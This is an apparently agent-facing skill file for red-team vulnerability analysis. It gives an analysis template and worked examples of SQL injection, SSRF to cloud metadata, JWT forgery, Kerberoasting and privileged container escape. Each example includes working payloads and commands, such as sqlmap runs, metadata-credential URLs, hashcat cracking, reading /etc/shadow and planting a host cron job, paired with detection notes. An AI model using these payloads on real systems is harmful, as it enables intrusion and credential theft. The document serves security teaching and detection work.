---
name: vuln-mechanics
description: "Deep-dive vulnerability mechanics — root cause, exploit chain, PoC approach, detection queries, and lab validation for any CVE or vulnerability class"
version: 2.0.0
metadata:
  hermes:
    tags: [vulnerability, CVE, exploit, mechanics, binary, web, cloud, detection, PoC, CWE]
    category: red-team
    requires_toolsets: [terminal]
---

# Vulnerability Mechanics Deep-Dive

Root cause analysis, exploit chains, detection rules, and lab-safe validation for any vulnerability.

## References

- `references/web-vuln-patterns.md` — Web vulnerability patterns, payloads, detection
- `references/binary-vuln-patterns.md` — Memory corruption, ROP, heap exploitation
- `references/cloud-vuln-patterns.md` — Cloud misconfigs and exploitation paths
- `references/ad-vuln-patterns.md` — Active Directory attack techniques
- `references/detection-queries.md` — Sigma/KQL/SPL detection skeletons
- `scripts/cvss_calc.py` — Interactive CVSS base score calculator

## When to Use

Trigger when the user:
- Asks how a specific vulnerability works at a technical level
- Wants to analyze a CVE (patch diff, root cause, exploit complexity)
- Needs PoC code for authorized lab testing
- Wants detection/mitigation for a specific vuln class
- Is learning a new technique category

## Quick Reference — Vuln Class Lookup

```
Web Injection:    SQLi, XSS, SSTI, SSRF, XXE, CMDi, LFI/RFI, LDAP injection
Auth/Session:     JWT flaws, OAuth misconfig, IDOR, auth bypass, session fixation
Memory Safety:    Buffer overflow, use-after-free, format string, integer overflow, heap spray
Cloud:            SSRF→IMDS, IAM misconfiguration, public storage, deserialization
AD/Windows:       Kerberoasting, NTLM relay, DCSync, AS-REP, ADCS ESC1-ESC8, Pass-the-Hash
Containers:       Privileged escape, hostPath mount, RBAC escalation, etcd access
```

## Analysis Template

For any vulnerability, cover these sections in order:

### 1. Root Cause
```
Vulnerability class: [CWE ID + name]
Root cause pattern: [what code/design decision enables it]
Affected component: [service, library, version range]
Trigger condition:  [what input or state is needed]
```

### 2. Preconditions
```
Authentication required? [yes/no/partial]
Network access?           [internet/intranet/local]
Special configuration?    [default / requires misconfig]
User interaction?         [none / victim must click]
Estimated skill level:    [script-kiddie / intermediate / expert]
```

### 3. Exploit Chain (lab scope)

Describe step-by-step from trigger to impact. Include:
- Actual payload or proof-of-concept approach
- Tool options and flags
- Common failure modes and fixes

### 4. Impact
```
CWE:     [e.g., CWE-89 SQL Injection]
CVSS:    [vector string] → [score]
Impact:  Confidentiality / Integrity / Availability
Blast radius: [single record / full DB / RCE / account takeover]
```

### 5. Detection

See `references/detection-queries.md` for ready-made skeletons.

**Log sources to enable:**
```
Web:      WAF logs, access logs, error logs
System:   Sysmon + audit policy, EDR process events
Cloud:    CloudTrail, Azure Monitor, GCP Cloud Audit
Network:  Flow logs, IDS/IPS signatures
```

### 6. Mitigation
```
Patch:           [version, CVE link]
Short-term fix:  [WAF rule, config change, disable feature]
Long-term fix:   [architectural change, code pattern]
Verify:          [safe test to confirm fix works]
```

### 7. Lab Validation Plan
```
Lab environment:  [minimal Docker setup / VM]
Non-destructive:  [confirm test doesn't affect real data]
Stop condition:   [succeed once, don't repeat]
Evidence:         [screenshot, HTTP request/response, log output]
```

---

## Common Vulnerability Mechanics

### SQL Injection

**Root cause:** User input concatenated into SQL query without parameterization.

```python
# Vulnerable
query = "SELECT * FROM users WHERE name = '" + username + "'"

# Exploit (lab) — classic union-based
username = "' UNION SELECT null, table_name, null FROM information_schema.tables -- "

# Exploit — blind time-based
username = "'; IF (1=1) WAITFOR DELAY '0:0:5' -- "

# Tool: sqlmap
sqlmap -u "https://target/search?q=test" --dbs --batch --level=3
sqlmap -u "https://target/api" --data='{"id":"1"}' --dbs --batch
```

**Detection:** WAF alerts for `UNION`, `SELECT`, `--`, `'`, `1=1` patterns; DB slow query logs.

---

### SSRF → Cloud Metadata

**Root cause:** Server fetches attacker-controlled URL, reaching internal services.

```
Payload → bypass attempt → cloud metadata:

Standard:   http://169.254.169.254/latest/meta-data/iam/security-credentials/
IPv6:       http://[::ffff:169.254.169.254]/latest/meta-data/
Decimal IP: http://2852039166/latest/meta-data/
DNS rebind: http://ssrf.attacker.com/ → resolves to 169.254.169.254
URL scheme: dict://169.254.169.254:80/latest
            gopher://169.254.169.254:80/_GET /latest HTTP/1.0

AWS IMDSv2 (requires session token first):
  Step 1: PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
  Step 2: GET http://169.254.169.254/latest/meta-data/ -H "X-aws-ec2-metadata-token: TOKEN"
```

**Detection:** Outbound requests to 169.254.x.x / fd00:ec2::254; excessive requests to internal-only domains.

---

### JWT Algorithm Confusion (alg:none / RS256→HS256)

**Root cause:** Server accepts JWT with `alg: none` or switches RS256 to HS256 and signs with public key as HMAC secret.

```python
# alg:none attack (lab)
import base64, json

header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b"=")
payload = base64.urlsafe_b64encode(json.dumps({"user":"admin","role":"superuser"}).encode()).rstrip(b"=")
token = f"{header.decode()}.{payload.decode()}."  # empty signature

# RS256 → HS256 confusion (lab — sign with server's public key as HMAC secret)
# Use jwt_tool: python3 jwt_tool.py <token> -X k -pk server_public.pem
```

**Detection:** JWT `alg` header != expected algorithm; anomalous role/privilege claims; repeated token decode attempts.

---

### Kerberoasting

**Root cause:** Any authenticated domain user can request service tickets for accounts with SPNs; tickets encrypted with service account password hash.

```bash
# Request tickets (lab — requires domain auth)
GetUserSPNs.py domain.local/user:pass -dc-ip 10.0.0.1 -request -output spns.txt

# Crack offline (never online — no account lockout)
hashcat -m 13100 spns.txt /usr/share/wordlists/rockyou.txt --force
john --format=krb5tgs spns.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

**Detection:** Event 4769 with EncryptionType 0x17 (RC4-HMAC); multiple service ticket requests from same user in short window; non-admin requesting admin service tickets.

---

### Container Escape — Privileged Container

**Root cause:** `--privileged` flag grants container full host capabilities including mounting host filesystem.

```bash
# Lab — from inside a privileged container
mount /dev/sda1 /mnt/host       # mount host root FS
cat /mnt/host/etc/shadow         # read host credentials
chroot /mnt/host bash            # pivot to host shell

# Or: write cron job to host
echo "*/1 * * * * root /tmp/shell.sh" >> /mnt/host/etc/cron.d/escape
```

**Detection:** `mount` syscall to block devices from container; `chroot` from container namespace; Falco rule: `container.privileged=true AND evt.type=mount`.

---

## CVSS Quick Calculator

```bash
# Use the included calculator
python scripts/cvss_calc.py

# Or inline
python scripts/cvss_calc.py --av N --ac L --pr N --ui N --s C --c H --i H --a H
# Output: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H → 10.0 CRITICAL
```
